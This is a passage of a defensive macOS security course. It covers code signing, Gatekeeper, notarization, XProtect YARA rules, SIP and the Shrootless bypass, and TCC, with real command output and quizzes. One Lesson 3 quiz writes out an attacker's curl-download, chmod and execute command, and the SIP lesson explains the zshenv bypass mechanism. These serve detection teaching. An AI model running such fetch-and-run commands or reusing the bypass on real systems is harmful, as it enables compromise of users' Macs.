# macOS security for defenders

How Macs defend themselves and how defenders watch them: signing, Gatekeeper, notarization, XProtect, SIP, TCC, launchd persistence, unified logs, Endpoint Security, MDM, FileVault, and real stealer cases.

Security · Core · 18 lessons · about 260 minutes · https://devdump.katkode.com/courses/macos-security

Why it matters: Tech companies run Mac fleets; corporate/IT security engineer ads; draft apple-platform-security repeated iOS material already taught.

Prerequisites: [OS security, privilege and isolation](https://devdump.katkode.com/courses/os-security-isolation.md)

## What you will learn

- Read codesign, spctl and syspolicy_check output and explain what a signature, Team ID and notarization prove
- Explain when Gatekeeper and XProtect run, and why pasted Terminal commands skip both
- Explain how SIP, the signed system volume and FileVault protect the OS and data, and how Shrootless bypassed SIP
- Describe TCC consent and the mechanism and fix of CVE-2020-9934, powerdir and the XCSSET bypass
- Find and triage launchd persistence and dylib injection risks with plists, codesign and the hardened runtime
- Use the unified log, Endpoint Security events and osquery tables to detect stealer and persistence activity
- Plan fleet controls with MDM, Automated Device Enrollment, PPPC and declarative management
- Investigate and respond to Atomic Stealer and 3CX-style compromises on Macs

## Lesson 1: How a Mac defends itself: the layers from boot to app

Picture one ordinary afternoon on a company Mac. Someone downloads `Notes-Setup.dmg` (a disk image file, the usual way Mac apps are shipped) from a search ad, opens it, types their password into a dialog, and gives the new app access to their Documents folder. Each of those steps passes a different macOS control, and each control answers a different question.

This course walks that path as a defender: what each control checks, what it does not check, how real attackers slipped past, and what evidence each step leaves for you. You know from the prerequisite course how a kernel, a reference monitor and a sandbox work. Here we apply that to the operating system that runs most tech-company laptops.

**The kernel.** macOS runs on XNU, part of Apple's open source Darwin operating system. Apple's [XNU repository](https://github.com/apple-oss-distributions/xnu) says the name is an acronym for "X is Not Unix" and describes XNU as a hybrid of the **Mach** kernel from Carnegie Mellon University, parts of **FreeBSD**, and **IOKit**, a C++ API for drivers. The same repository has a `security` directory for mandatory access check policy interfaces: the hooks that SIP (System Integrity Protection, lesson 6) and the sandbox use, the macOS version of the reference monitor idea.

**Mach-O** (Mach object) is the executable file format, the macOS counterpart of Linux's ELF (Executable and Linking Format).

**Animation: The questions macOS asks, in the order a download meets them**
1. A file arrives from the internet. Nothing has run yet. The first questions are about trust: who signed it, and has Apple scanned it?
2. XProtect checks the code against Apple's malware signatures at first launch. Apple calls Gatekeeper, notarization and XProtect its layers for preventing launch and blocking known malware.
3. Once running, the process is limited by how it was signed (hardened runtime) and by the sandbox, then must ask the user (TCC) before reading protected data.
4. Even as root it cannot rewrite the operating system: SIP and the signed system volume protect the OS itself.
5. Across all of it, defenders observe through Endpoint Security and the unified log, and set policy on every Mac through mobile device management (MDM). The rest of the course takes each box in turn.

Apple's [Platform Security guide](https://support.apple.com/guide/security/protecting-against-malware-sec469d47bd8/web) structures malware defence in three layers:

1. **Prevent launch** of malware: the App Store, or Gatekeeper combined with notarization.
2. **Block** malware that reaches a Mac from running: Gatekeeper, notarization and XProtect.
3. **Remediate** malware that has run: XProtect.

Notice what is missing: nothing in that list stops a user from typing a command into Terminal, or from handing their password to a convincing dialog (macOS 26.4 adds checks on pasted commands, covered in lesson 16, but they are a later, behaviour-based layer). Those gaps are where most real Mac compromises of the last few years happened, and they are why defenders need visibility (lessons 11 to 13) as well as prevention.

> **warn:** "Macs don't get viruses" is a myth defenders still meet. Information stealers such as Atomic Stealer (lesson 16) have been sold to criminals as a monthly service since 2023, and Microsoft documented new campaigns delivering them to Macs in 2026. The built-in controls are strong, but they mostly decide what may *launch*; social engineering goes around them.

> **key:** Each macOS control answers one question. When you investigate a Mac incident, ask which question the attacker never had to face: was the code never quarantined, was it signed and notarized, did the user approve a prompt, did it run as a script rather than an app?

**Quiz:** A user pastes a command from a web page into Terminal, and it downloads and runs a shell script. Which layer from Apple's three-layer model was designed to stop this first step?
A. Prevent launch: Gatekeeper and notarization check the script before it runs
B. SIP, because the script runs as the user
C. TCC, because Terminal is a protected app
D. None of them directly: the three layers are built around apps and files, so a typed command skips the launch checks

*Answer:* D. None of them directly: the three layers are built around apps and files, so a typed command skips the launch checks. Gatekeeper and notarization evaluate apps and files that arrive with quarantine. A command typed by the user is the user acting. Later layers (XProtect behaviour rules, TCC, logging) may still catch what the script does, which is why defenders need more than launch checks. macOS 26.4 adds checks on pasted commands (lesson 16), but they are later, behaviour-based layers, not the launch checks.

**Quiz:** Which statement about XNU is supported by Apple's own source repository?
A. It is a pure microkernel with every driver in user space
B. It combines Mach from Carnegie Mellon with FreeBSD components and the IOKit driver API
C. It is the Linux kernel with Apple patches
D. XNU stands for "Extended NeXT Unix"

*Answer:* B. It combines Mach from Carnegie Mellon with FreeBSD components and the IOKit driver API. Apple's XNU README describes a hybrid kernel: Mach plus FreeBSD components plus IOKit, and expands the acronym as "X is Not Unix".

## Lesson 2: Code signing: what a signature on a Mac proves

Start with a tiny program. We compile a two-line C file for Apple silicon and ask `codesign` what it sees. We never signed it ourselves, yet it already has a signature: Apple's [Big Sur release notes](https://developer.apple.com/documentation/macos-release-notes/macos-big-sur-11_0_1-universal-apps-release-notes) state that on Apple silicon "the operating system enforces that any executable must be signed before it's allowed to run", and that "a simple ad-hoc signature is sufficient". The linker adds that ad hoc signature for you.

```
% cat hello.c
#include <stdio.h>
int main(void) { puts("hello from a toy app"); return 0; }
% clang -O2 -o hello hello.c && ./hello
hello from a toy app
% codesign -dv ./hello
Identifier=hello
Format=Mach-O thin (arm64)
CodeDirectory v=20400 size=382 flags=0x20002(adhoc,linker-signed) hashes=9+0 location=embedded
Signature=adhoc
Info.plist=not bound
TeamIdentifier=not set
Sealed Resources=none
Internal requirements=none
```
*Real output, macOS 26 on Apple silicon (the Executable= path line is omitted). Signature=adhoc: hashes but no certificate, so no identity.*

**What is inside a signature.** The core is the **Code Directory**: a list of hashes, one per page of the executable (`hashes=9+0` means nine page hashes and no special slots here). The hash of the Code Directory itself is the **cdhash**, a fingerprint of exactly this code. A real signature then signs the Code Directory with a certificate; an **ad hoc** signature has the hashes but no certificate.

Because pages are checked as they are loaded, changing one byte breaks the match. The `kill` flag you will see on real apps means, in `codesign`'s manual, that code "will die when it becomes dynamically invalid".

**Animation: Page hashes in the Code Directory catch one changed byte**
1. Signing hashes every page of the executable and stores the list in the Code Directory. Hash values here are shortened, illustrative labels, not real SHA-256 output.
2. We overwrite one byte in page 4 of a copy. Its hash no longer matches the stored one; every other page still matches.
3. When the kernel maps the changed page it finds the mismatch and kills the process. In the real run below the tampered copy died with exit status 137 (128 + 9, SIGKILL).

**Predict:** We copy `hello`, overwrite one byte in the middle of the copy with `dd`, and run the copy. What happens on Apple silicon?

*Answer:* `codesign --verify` reports `invalid signature (code or signature have been modified)`, and running it prints nothing: the shell reports exit status 137, which is 128 plus signal 9, SIGKILL. The kernel killed the process when the modified page failed its hash check. On Apple silicon every native executable must carry a valid signature, even an ad hoc one.

```
% codesign -dvv "/Applications/Google Chrome.app"
Identifier=com.google.Chrome
Format=app bundle with Mach-O universal (x86_64 arm64)
CodeDirectory v=20500 size=765 flags=0x12a00(kill,restrict,library-validation,runtime) hashes=13+7 location=embedded
...
Authority=Developer ID Application: Google LLC (EQHXZ8M8AV)
Authority=Developer ID Certification Authority
Authority=Apple Root CA
...
Notarization Ticket=stapled
...
TeamIdentifier=EQHXZ8M8AV
...
% codesign -dvv /bin/ls
Identifier=com.apple.ls
...
Platform identifier=26
...
Authority=macOS Software Signing
Authority=Apple Code Signing Certification Authority
Authority=Apple Root CA
...
TeamIdentifier=not set
...
```
*Real output, trimmed with .... A third-party app signed with a Developer ID certificate, and an Apple platform binary.*

Read the **Authority** lines bottom-up: a chain from Apple Root CA down to the signing certificate. Three kinds of signer matter to defenders:

- **Apple platform code** (`macOS Software Signing`, a `Platform identifier`, no Team ID): part of the OS.
- **Developer ID**: a certificate Apple issues to a registered developer to distribute outside the App Store. The **Team ID** (here `EQHXZ8M8AV`) is, per Apple's guide, a 10-character alphanumeric string tied to that developer account; it is the most useful single field for allowing or blocking a vendor.
- **Ad hoc**: no identity at all, only integrity.

Apple's [guide](https://support.apple.com/guide/security/app-code-signing-process-sec3ad8e6e53/web) separates the two jobs: code signing proves the developer's software "hasn't been tampered with since the developer built and signed it"; notarization (lesson 4) proves Apple scanned it.

> **warn:** A valid signature says *who* built the code and that it is unchanged. It does not say the code is safe. Attackers sign malware with Developer ID certificates obtained under real or stolen identities, and in the 3CX case (lesson 17) the vendor's own build system signed the trojanised app.

**Quiz:** A binary shows `Signature=adhoc` and `TeamIdentifier=not set`. What can you conclude?
A. It was notarized by Apple
B. Its pages match the stored hashes, but no certificate ties it to any developer
C. It is an Apple platform binary
D. It cannot run on Apple silicon

*Answer:* B. Its pages match the stored hashes, but no certificate ties it to any developer. Ad hoc means integrity without identity: the Code Directory hashes exist, but nothing is signed with a certificate. Apple silicon accepts ad hoc signatures for running locally, so it can run; it just tells you nothing about who made it.

**Quiz:** You want an allowlist rule that keeps working when a vendor ships a new version of its app. Which field is the best match?
A. The Team ID from the signing certificate
B. The cdhash
C. The file's SHA-256
D. The file name

*Answer:* A. The Team ID from the signing certificate. A cdhash or file hash changes with every build. The Team ID stays the same across all of that developer's signed releases, which is why allowlisting tools such as Santa (lesson 12) and MDM policies support it.

## Lesson 3: Quarantine and Gatekeeper: the first-launch check

Gatekeeper is not a scanner that watches every file. It is a check at a specific moment, triggered by a specific marker. Apple engineer Quinn "The Eskimo!" of Developer Technical Support explains it in [Resolving Trusted Execution Problems](https://developer.apple.com/forums/thread/706442): when Safari downloads a zip archive it sets the `com.apple.quarantine` extended attribute (a piece of metadata stored alongside the file); Archive Utility copies that marker to the files it unpacks; and "running a quarantined app always invokes Gatekeeper".

The same post lists what does **not** quarantine: "Unix-y networking tools, like `curl` and `scp`, don't quarantine the files they download", and `tar` and `unzip` do not pass quarantine on to what they unpack.

```
% xattr -l Toy.app
com.apple.provenance:
% ditto Toy.app Downloaded-Toy.app
% xattr -w com.apple.quarantine "0083;6b046560;Safari;" Downloaded-Toy.app
% xattr -l Downloaded-Toy.app
com.apple.provenance:
com.apple.quarantine: 0083;6b046560;Safari;
% spctl --assess --type execute -vv Downloaded-Toy.app
Downloaded-Toy.app: rejected
% spctl --assess --type execute -vv "/Applications/Google Chrome.app"
/Applications/Google Chrome.app: accepted
source=Notarized Developer ID
origin=Developer ID Application: Google LLC (EQHXZ8M8AV)
```
*Real output on a toy app built in a scratch folder. We set the quarantine attribute by hand to imitate a browser download (Apple: not API; apps use quarantinePropertiesKey). Never opened. spctl rejects the unquarantined Toy.app too; quarantine decides whether Gatekeeper runs at launch.*

`spctl` (its manual page is titled "SecAssessment system policy security"; SecAssessment is the system policy API it drives) asks the same policy engine Gatekeeper uses. Our ad hoc toy is **rejected**: it has no Developer ID and no notarization. Chrome is **accepted** with `source=Notarized Developer ID`.

`syspolicy_check distribution` runs, in its manual's words, "the same checks on your app as macOS does when determining if your app can be executed", and explains failures:

```
% syspolicy_check distribution Toy.app
App has failed one or more pre-distribution checks.
Adhoc Signed App      Severity: Warning
Notary Ticket Missing Severity: Fatal
```

(real output, condensed). The `com.apple.provenance` attribute fits another line in Apple's [guide](https://support.apple.com/guide/security/gatekeeper-and-runtime-protection-sec5599b66df/web): Gatekeeper "also tracks the provenance of files written by downloaded software".

**Animation: One download, one first launch**
1. The browser saves the download and marks it with com.apple.quarantine (which app, when).
2. The user double-clicks the app. Because it is quarantined, the system invokes Gatekeeper before any of its code runs.
3. Gatekeeper checks the Developer ID signature, that the code is unaltered, and the notarization ticket (stapled, or looked up online), plus revocations.
4. All good: Gatekeeper still asks the user once, so a file posing as a document cannot run code silently.
5. A file fetched with curl has no quarantine. Opening it never reaches Gatekeeper at all. This is the gap paste-and-run attacks use.

**Overrides.** Apple's [developer news of 6 August 2024](https://developer.apple.com/news/?id=saqachfa) announced that in macOS Sequoia (15) "users will no longer be able to Control-click to override Gatekeeper when opening software that isn't signed correctly or notarized"; they must go to System Settings, Privacy & Security, and click Open Anyway. On macOS 15 or later the Endpoint Security API reports these overrides as an event (`gatekeeper_user_override` in `eslogger`), so a fleet can log every one.

**Translocation.** Apple's guide also says that when necessary Gatekeeper opens apps "from randomized, read-only locations", so a malicious plug-in shipped next to a benign app is not loaded automatically.

**Policy.** Managed Macs can restrict users to App Store apps, or App Store plus identified developers, and block the override; MITRE ATT&CK tracks bypass attempts as [T1553.001 Gatekeeper Bypass](https://attack.mitre.org/techniques/T1553/001/).

> **warn:** Gatekeeper is a first-launch, quarantine-triggered check. Removing the attribute (`xattr -d`), fetching with `curl`, or running a script through `bash` or `osascript` means it is never asked. Treat a process tree of browser or chat app, then Terminal, then curl, then shell or osascript as a detection signal, not as something Gatekeeper already covered.

**Quiz:** An attacker's instructions tell the victim to run `curl -o /tmp/x https://... && chmod +x /tmp/x && /tmp/x`. Why does Gatekeeper not prompt?
A. Because /tmp is protected by SIP
B. Because chmod removes the signature
C. Because Gatekeeper only checks apps from the App Store
D. Because curl does not set the quarantine attribute, so the launch never invokes Gatekeeper

*Answer:* D. Because curl does not set the quarantine attribute, so the launch never invokes Gatekeeper. Apple's DTS notes that curl does not quarantine downloads. Without the attribute the first-launch assessment is never triggered. The binary still needs a valid (even ad hoc) signature to run on Apple silicon, which attackers can add trivially.

**Quiz:** On macOS Sequoia a user wants to open an unnotarized app anyway. What changed compared with earlier versions?
A. It is now impossible to open unnotarized software
B. The app must be re-signed by IT
C. Gatekeeper is turned off for admin users
D. Control-click and Open no longer overrides; the user must approve it in System Settings, Privacy & Security

*Answer:* D. Control-click and Open no longer overrides; the user must approve it in System Settings, Privacy & Security. Apple's August 2024 note: the Control-click override is gone in Sequoia; the user reviews security information and clicks Open Anyway in System Settings. That extra step is also reported to Endpoint Security clients.

## Lesson 4: Notarization, revocation and the Shlayer lesson

**Notarization** is Apple's automated malware scan for software distributed outside the App Store. Apple's [developer documentation](https://developer.apple.com/documentation/security/notarizing-macos-software-before-distribution) is precise about what it is and is not: "Notarization of macOS software is not App Review. The Apple notary service is an automated system that scans your software for malicious content, checks for code-signing issues, and returns the results to you quickly."

A tiny example: a developer finishes `Notes.app`, signs it with their Developer ID certificate, turns on the hardened runtime, adds a secure timestamp, and uploads it with `notarytool`. Shortly after, the service returns a **ticket**. The developer **staples** it to the app (attaches it to the file) so Gatekeeper can check it even offline; the ticket is also published online.

**Animation: From upload to revocation**
1. The developer signs with a Developer ID certificate (hardened runtime and secure timestamp are required) and uploads with notarytool.
2. No known malware found: the service issues a ticket and publishes it online. The developer staples it to the app.
3. Gatekeeper sees the ticket at first launch and allows the app after the user confirms.
4. A researcher reports that a notarized app is malware. Apple revokes the Developer ID certificate and issues revocation tickets.
5. Macs fetch revocation tickets in the background, more often than XProtect updates, and Gatekeeper now blocks the app even though it was notarized.

Apple's documentation sets the rules: since macOS 10.15 (Catalina), all software built after 1 June 2019 and distributed with Developer ID must be notarized; the service requires a Developer ID certificate, the hardened runtime (lesson 9) and a secure timestamp. Apple's [malware guide page](https://support.apple.com/guide/security/protecting-against-malware-sec469d47bd8/web) adds the response side: revocation tickets can be issued even for apps that were previously notarized, and "checks for revocation tickets happen in the background much more frequently than even the background updates that push new XProtect signatures".

Notarization also leaves an audit trail: Apple says the notary service records the software distributed with your signing key, so if that key leaks you can ask Apple to revoke the tickets for versions you did not build.

**Case: Shlayer gets notarized (August 2020).** Shlayer is adware that, as TechCrunch summarised, intercepts encrypted web traffic and replaces websites and search results with its own ads; Kaspersky had called it the "most common threat" Macs faced in 2019. On 31 August 2020 [TechCrunch reported](https://techcrunch.com/2020/08/31/apple-notarized-mac-malware/) that Peter Dantini, working with Mac security researcher Patrick Wardle, had found a malware campaign disguised as an Adobe Flash installer whose payloads were **notarized**. The researchers said it was the first Mac malware inadvertently notarized by Apple ("As far as I know, this is a first," Wardle wrote).

Apple told TechCrunch it "revoked the identified variant, disabled the developer account, and revoked the associated certificates". Wardle reported the attackers were back soon after with a new notarized payload, which Apple also blocked.

> **key:** Notarization means "Apple's automated scan found nothing known-bad when this was uploaded". It is not a review of intent, and it can be fooled by code that only turns malicious later or hides its payload. Its real strength is speed of revocation once something is reported.

**Defender's view.**

- **Prevent**: keep Gatekeeper at App Store and identified developers, and block overrides through MDM where the business allows.
- **Detect**: `spctl --assess -vv` shows `source=Notarized Developer ID` and the Developer ID name; record the Team ID of every app in your fleet inventory (lesson 13) so a newly seen Team ID stands out.
- **Respond**: when a vendor's Team ID is implicated (as in 3CX, lesson 17), block it with your endpoint tool rather than waiting for Apple's revocation to reach every Mac.

**Quiz:** A colleague says "the installer is notarized, so it is safe to approve". What is the most accurate reply?
A. Correct: notarized apps are reviewed by Apple staff
B. Notarization only means an automated scan found no known malware at upload time; Shlayer was notarized twice in 2020
C. Notarization only applies to App Store apps
D. Notarization means the app is sandboxed

*Answer:* B. Notarization only means an automated scan found no known malware at upload time; Shlayer was notarized twice in 2020. Apple itself says notarization is not App Review. Shlayer's notarized payloads show that scanning for known malicious content misses new or disguised code.

**Quiz:** Apple wants to stop a notarized app that turns out to be malicious as fast as possible on every Mac. Which mechanism does its guide say is fastest?
A. A notarization revocation ticket checked in the background
B. A macOS point release
C. A new XProtect YARA signature
D. Removing the app from the App Store

*Answer:* A. A notarization revocation ticket checked in the background. Apple's malware page says revocation-ticket checks happen in the background much more frequently than XProtect signature updates, so revocation is the quickest block for a known-bad, previously notarized app.

## Lesson 5: XProtect: Apple's built-in signatures and remediators

**XProtect** is the antivirus built into macOS. Apple's [guide](https://support.apple.com/guide/security/protecting-against-malware-sec469d47bd8/web) says it uses **YARA** signatures; YARA's [documentation](https://yara.readthedocs.io/en/stable/) describes YARA as "a tool aimed at (but not limited to) helping malware researchers to identify and classify malware samples" by describing families "based on textual or binary patterns".

XProtect checks for known malicious content when an app is first launched, when an app has been changed in the file system, and when its signatures are updated. Apple checks for signature updates daily, independent of OS updates. When it finds known malware it blocks it, moves it to the Trash and alerts the user. The rules are generic enough to catch variants even when the attacker re-signs them under a new developer account, which a revocation, tied to one ticket or one certificate, cannot.

```
% xprotect version
Version: 5342 Installed: 2026-05-09 04:44:25 +0000
% B=/var/protected/xprotect/XProtect.bundle/Contents/Resources
% grep -c '^rule ' $B/XProtect.yara
461
% plutil -extract CFBundleShortVersionString raw /Library/Apple/System/Library/CoreServices/XProtect.bundle/Contents/Info.plist
5287
% ls /Library/Apple/System/Library/CoreServices/XProtect.app/Contents/MacOS/ | head -5
XProtect
XProtectRemediatorAdload
XProtectRemediatorBadGacha
XProtectRemediatorBlueTop
XProtectRemediatorBundlore
```
*Real output, read-only. Since macOS 15 the live, updated bundle is in /var/protected/xprotect; the CoreServices copy (5287 here) is only a fallback. The YARA file is world-readable; the installed date is a staleness check on a fleet.*

Here is one of Apple's rules from that file, unchanged except for layout. The strings are hex bytes; the condition says when the rule fires.

```
rule XProtect_MACOS_54d6414 {
  strings:
    $a  = { 23 21 }
    $b1 = { 6d 6b 74 65 6d 70 }
    $b2 = { 74 61 69 6c 20 2d 63 20 22 }
    $b3 = { 66 75 6e 7a 69 70 20 2d 22 }
    $b4 = { 63 68 6d 6f 64 20 2b 78 }
    $b5 = { 6e 6f 68 75 70 }
    $c1 = { 50 4b 03 04 }
  condition:
    filesize < 100KB and $a at 0 and (all of ($b*)) and $c1
}
```
*Copied from XProtect.yara on macOS 26.7.1 (meta fields omitted).*

Decoding the strings (code below) shows a shell script (`#!` at offset 0) that uses `mktemp`, `tail -c`, `funzip`, `chmod +x` and `nohup`, and also contains a zip header (`PK` followed by bytes 3 and 4). That is the shape of a script carrying a zip archive appended to itself, cutting it out and running it in the background.

```
b = [bytes.fromhex(h) for h in
     ["6d6b74656d70", "7461696c202d632022", "66756e7a6970202d22",
      "63686d6f64202b78", "6e6f687570"]]
print([s.decode() for s in b])

def rule_54d6414(data: bytes) -> bool:
    # filesize < 100KB and $a at 0 and (all of ($b*)) and $c1
    return (len(data) < 100 * 1024 and data.startswith(b"#!")
            and all(s in data for s in b) and b"PK\x03\x04" in data)

setup = b"#!/bin/sh\nd=$(mktemp -d)\nchmod +x ./tool\n"
odd   = b"#!/bin/sh\n" + b" ".join(b) + b"\nPK\x03\x04..."
print("ordinary script:", rule_54d6414(setup))
print("all five strings + zip header:", rule_54d6414(odd))
# ['mktemp', 'tail -c "', 'funzip -"', 'chmod +x', 'nohup']
# ordinary script: False
# all five strings + zip header: True
```
*Real run (Python 3). The rule's condition rewritten as Python on in-memory test strings: no real malware involved.*

**Animation: The rule fires only when every condition holds**
1. The condition is an AND: a #! at offset 0, all five $b strings, and a zip header, in a file under 100 KB.
2. An ordinary installer script shares some strings (mktemp, chmod +x) but misses the rest: no match. Specific combinations keep false positives low.
3. A script with every string and an appended zip matches. One rule covers every variant built from that template, whatever its hash.

**Beyond signatures.** Apple's guide describes two more engines: a **remediation** engine (the `XProtectRemediator...` programs above, each named after a malware family) that removes infections using updates Apple delivers and keeps checking periodically, and a **behavioural** engine that detects unknown malware by what it does. On macOS 26.4 or later, Apple's [Terminal and script protections](https://support.apple.com/guide/security/terminal-and-script-protections-sece3b202c4b/web) extend XProtect to pasted commands and to every AppleScript execution (lesson 16).

**For defenders**, XProtect is not silent: Endpoint Security clients receive `xp_malware_detected` and `xp_malware_remediated` events, including which signature fired, so your EDR (endpoint detection and response) tool or `eslogger` can centralise them.

**Quiz:** A new Shlayer variant is rebuilt with a different hash every hour. Which built-in control is best placed to catch it without Apple seeing each copy?
A. An XProtect YARA rule matching patterns shared by the family
B. A notarization revocation ticket
C. SIP
D. The quarantine attribute

*Answer:* A. An XProtect YARA rule matching patterns shared by the family. A revocation names one notarized build or one developer certificate, and Shlayer's operators kept getting new ones. A YARA rule describes patterns common to the family, so new builds still match, whoever signed them. Apple's guide makes exactly this contrast.

**Quiz:** When does XProtect's signature scan run, according to Apple?
A. At an app's first launch, when the app changes on disk, and when signatures update
B. Continuously on every file read
C. Only during OS updates
D. Only when the user runs a manual scan

*Answer:* A. At an app's first launch, when the app changes on disk, and when signatures update. Apple lists those three triggers (macOS 10.15 or later). It is not a continuous file scanner, which is one reason third-party EDR still adds value.

## Lesson 6: SIP and the signed system volume: root is not enough

On a classic Unix system, root can change anything, including the OS itself. macOS deliberately breaks that rule. **System Integrity Protection (SIP)** uses, in Apple's [words](https://support.apple.com/guide/security/system-integrity-protection-secb7ea06b49/web), "kernel permissions to limit writability of critical system files", and applies this policy "to every process running on the system, regardless of whether that process is running sandboxed or with administrative privileges". It is mandatory access control from the prerequisite course: a policy users cannot override. SIP has been on by default since OS X 10.11 (El Capitan). Microsoft's researchers note it is also known as **rootless**, the name still visible in its configuration file.

```
% csrutil status
System Integrity Protection status: enabled.
% csrutil authenticated-root status
Authenticated Root status: enabled
% ls -lOd /System /usr /usr/local
drwxr-xr-x@ 10 root  wheel  restricted         320 Sep 24 19:06 /System
drwxr-xr-x@ 11 root  wheel  restricted,hidden  352 Sep 24 19:06 /usr
drwxr-xr-x  10 root  wheel  sunlnk             320 Nov 19 17:10 /usr/local
% ls -lO /System/Library/Sandbox/rootless.conf
-rw-r--r--  1 root  wheel  restricted,compressed 5331 Sep 24 19:06 /System/Library/Sandbox/rootless.conf
```
*Real output, read-only. The restricted flag marks SIP-protected paths; /usr/local is deliberately left writable for admins and package managers.*

SIP can only be turned off from recoveryOS (the separate recovery system you boot into), not from a running macOS, so malware with root cannot simply disable it. A small set of Apple processes need to write protected paths, for example the installer. Microsoft's [Shrootless write-up](https://www.microsoft.com/en-us/security/blog/2021/10/28/microsoft-finds-new-macos-vulnerability-shrootless-that-could-bypass-system-integrity-protection/) lists the entitlements that grant this: `com.apple.rootless.install` bypasses SIP's file system checks, and `com.apple.rootless.install.heritable` passes that power to child processes. Only Apple can sign code with them, which makes those processes prime targets.

**Animation: Shrootless (CVE-2021-30892): a child that inherited too much**
1. Setup: malware already has root but SIP still blocks writes to protected paths. It writes /etc/zshenv, a file zsh reads at every start, even non-interactive.
2. An Apple-signed package with a post-install script is installed. system_installd, which holds the heritable rootless entitlement, runs the script with zsh.
3. zsh sources /etc/zshenv first. The attacker's commands now run in a process that SIP trusts, and can write protected locations.
4. Apple's fix in macOS 12.0.1 (25 October 2021): "An inherited permissions issue was addressed with additional restrictions." The trust no longer flows to attacker-controlled shell startup files.

Jonathan Bar Or of Microsoft is credited in Apple's [macOS Monterey 12.0.1 notes](https://support.apple.com/en-us/HT212869). Microsoft also pointed out that the per-user `~/.zshenv` behaves the same way and needs no root, so it is a persistence and privilege trap on its own.

**Defender's view.** Prevent: patch; SIP stays on in every baseline. Detect: alert on writes to `/etc/zshenv` and `~/.zshenv`, and on `csrutil` or recovery-mode SIP changes reported by your MDM or by osquery's `sip_config` table (lesson 13). Respond: a confirmed SIP bypass means the OS itself may be modified; reinstall rather than clean.

**The signed system volume (SSV).** Since macOS 11 the OS lives on a read-only volume protected cryptographically. Apple's [SSV page](https://support.apple.com/guide/security/signed-system-volume-security-secd698747c9/web) explains: every file's data is hashed with SHA-256, the hashes sit in the file system's metadata tree, which is itself hashed like a Merkle tree (a tree where each parent stores the hash of its children), so the root hash, the **seal**, covers every byte. Apple signs the seal. On Apple silicon the bootloader verifies it before starting the kernel, and data that fails its hash on read is never returned.

**Animation: The seal: one hash that covers every byte**
1. Each block of file data is hashed; the hashes live in metadata nodes, which are hashed again up to a single seal that Apple signs.
2. Someone changes launchd's bytes on disk while the Mac is off. Its hash no longer matches what node A recorded.
3. If the attacker also rewrites the hashes above it, the seal no longer verifies at boot: startup halts and the user is prompted to reinstall. If not, the data fails its hash when read and is never returned.

> **tip:** Newer macOS versions move some OS parts into **cryptexes**, sealed disk images that Apple can patch between full updates (used for Rapid Security Responses from macOS 13, and for Background Security Improvements in macOS 26.1 or later). That is why `/Applications/Safari.app` on a current Mac is a symlink into `/System/Cryptexes/App/...`.

**Quiz:** Malware gains root on a Mac with SIP enabled and tries to replace `/usr/bin/sudo`. What happens?
A. It succeeds, because root can write anywhere
B. It succeeds only if the Mac has no FileVault
C. macOS asks the user for permission
D. The write is denied: SIP applies to every process, including root

*Answer:* D. The write is denied: SIP applies to every process, including root. Apple's SIP page: the policy applies regardless of administrative privileges. /usr is also on the read-only signed system volume. Root malware has to go through an entitled Apple process or a bug, as Shrootless did.

**Quiz:** Why did Shrootless need an Apple-signed package?
A. Apple packages are not scanned by XProtect
B. Apple packages disable Gatekeeper
C. Its installer daemon holds a heritable entitlement that lets child processes bypass SIP, and the post-install script ran as such a child
D. zsh is only used by Apple packages

*Answer:* C. Its installer daemon holds a heritable entitlement that lets child processes bypass SIP, and the post-install script ran as such a child. The SIP bypass was borrowed trust: system_installd's heritable rootless entitlement flowed to the zsh child, and zsh read the attacker's /etc/zshenv. Apple's fix restricted what is inherited.

## Lesson 7: TCC: consent prompts, the databases and who is asking

You have seen the dialog: "Zoom would like to access the camera". Behind it is **TCC**, Transparency, Consent, and Control; Apple's [guide](https://support.apple.com/guide/security/controlling-app-access-to-files-secddd1d86a6/web) states the goal as users having "full transparency, consent, and control over what apps are doing with their data". Microsoft's researchers date it to OS X Mountain Lion in 2012.

TCC is a second permission system on top of Unix file permissions. Your shell can read `~/Documents` by Unix rules, yet a new app running as you is stopped until you consent. That is the point: malware running as the user should not get the user's private data for free.

**What TCC guards on macOS**, per Apple: Calendars, Camera, Contacts, Microphone, Photos, Reminders, Speech recognition, Input Monitoring (keystrokes), Screen Recording, and System Settings; files in Desktop, Documents, Downloads, iCloud Drive, network and removable volumes (macOS 10.15 or later); Full Disk Access (access to the whole storage device); and Accessibility and Automation (Apple events, one app scripting another), which, Apple notes, "require user permission to help ensure that they don't circumvent other protections".

Some of these the user approves at a prompt; for others (Accessibility, Full Disk Access) the user has to go into System Settings, Privacy & Security, and switch the app on.

**Animation: First request, prompt, and remembered answer**
1. Zoom asks for the camera. The request goes to tccd, the TCC daemon (one runs per user, one as root).
2. tccd looks for a stored decision for this app's code identity and this service. None exists yet.
3. So the user is prompted. Their answer is written to the database with the app's code requirement (csreq).
4. Next time the record answers without a prompt, but only for code that still satisfies the stored requirement. A different binary claiming the same name does not match.

Microsoft's [powerdir write-up](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/) describes the storage: a **user database** at `~/Library/Application Support/com.apple.TCC/TCC.db` and a **system database** at `/Library/Application Support/com.apple.TCC/TCC.db`, both SQLite. Camera and microphone access sit in the user database; Full Disk Access and Screen Capture in the system one. The system database is protected by SIP, and reading either requires Full Disk Access. (We do not open them in this course: doing so needs Full Disk Access, which is exactly the point.)

The `csreq` column holds the app's **designated requirement**, the rule from its code signature that says which future code counts as "the same app":

```
% codesign -d -r- "/Applications/Google Chrome.app" | tail -1
designated => (identifier "com.google.Chrome" or identifier "com.google.Chrome.beta" or
  identifier "com.google.Chrome.dev" or identifier "com.google.Chrome.canary") and anchor apple
  generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate
  leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = EQHXZ8M8AV
% codesign -d -r- Toy.app | tail -1
# designated => cdhash H"8d668a6cea815a22e53ee19af9cb9c5fc2bc2bbf"
```
*Real output (line breaks added). Chrome's requirement names the bundle IDs, an Apple-issued Developer ID chain and Team ID EQHXZ8M8AV, so updates keep their grants. The ad hoc toy is pinned to one cdhash.*

**The responsible process.** TCC attributes a request to the app *responsible* for it, not only to the process that made the system call. The `eslogger` manual shows why that matters: run from Terminal, `eslogger` works only if Terminal itself has Full Disk Access. Everything launched from a terminal that holds Full Disk Access inherits that reach, which is why attackers aim to get a terminal, or a user, to grant it.

